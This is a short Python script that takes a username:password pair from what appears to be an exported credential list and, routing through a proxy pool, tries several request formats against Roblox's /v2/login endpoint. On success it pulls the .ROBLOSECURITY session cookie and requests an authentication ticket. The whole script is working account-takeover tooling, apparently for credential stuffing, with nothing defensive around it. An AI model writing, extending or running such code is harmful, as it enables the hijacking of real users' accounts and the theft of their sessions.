"""Find the working /v2/login payload shape, then test BR-born session vs ticket."""
import re

import requests

br = [ln.strip() for ln in open("br_pool.txt", encoding="utf-8", errors="replace")
      if ln.strip() and not ln.startswith("#")]

acct = None
for line in open("export_10_third.txt", encoding="utf-8", errors="replace"):
    parts = line.rstrip("\n").split(":", 2)
    if len(parts) == 3:
        acct = parts
        break
uname, pw = acct[0], acct[1]
print("account:", uname)

P = {"http": br[0], "https": br[0]}
variants = [
    ("json cusername", "json", {"ctype": "Username", "cusername": uname, "cpassword": pw}),
    ("json cUsername", "json", {"ctype": "Username", "cUsername": uname, "cPassword": pw}),
    ("form cusername", "form", {"ctype": "Username", "cusername": uname, "cpassword": pw}),
]
for label, kind, payload in variants:
    s = requests.Session()
    s.trust_env = False
    r0 = s.post("https://auth.roblox.com/v2/login", json={}, timeout=30, proxies=P)
    csrf = r0.headers.get("x-csrf-token")
    kwargs = {"json": payload} if kind == "json" else {"data": payload}
    r = s.post("https://auth.roblox.com/v2/login",
               headers={"x-csrf-token": csrf or "", "Content-Type": "application/json"},
               timeout=30, proxies=P, **kwargs)
    ck = next((c.value for c in s.cookies if c.name == ".ROBLOSECURITY"), None)
    print(f"  {label:16s} status={r.status_code} cookie={'yes' if ck else 'no'} body={r.text[:90]}")
    if ck:
        t = s.post("https://auth.roblox.com/v1/authentication-ticket",
                   headers={"rbxauthenticationnegotiation": "1",
                            "referer": "https://www.roblox.com/camel",
                            "Content-Type": "application/json",
                            "x-csrf-token": csrf or ""},
                   cookies={".ROBLOSECURITY": ck}, timeout=30, proxies=P)
        print(f"  {label:16s} ticket={t.status_code} "
              f"header={'yes' if t.headers.get('rbx-authentication-ticket') else 'no'}")
        break
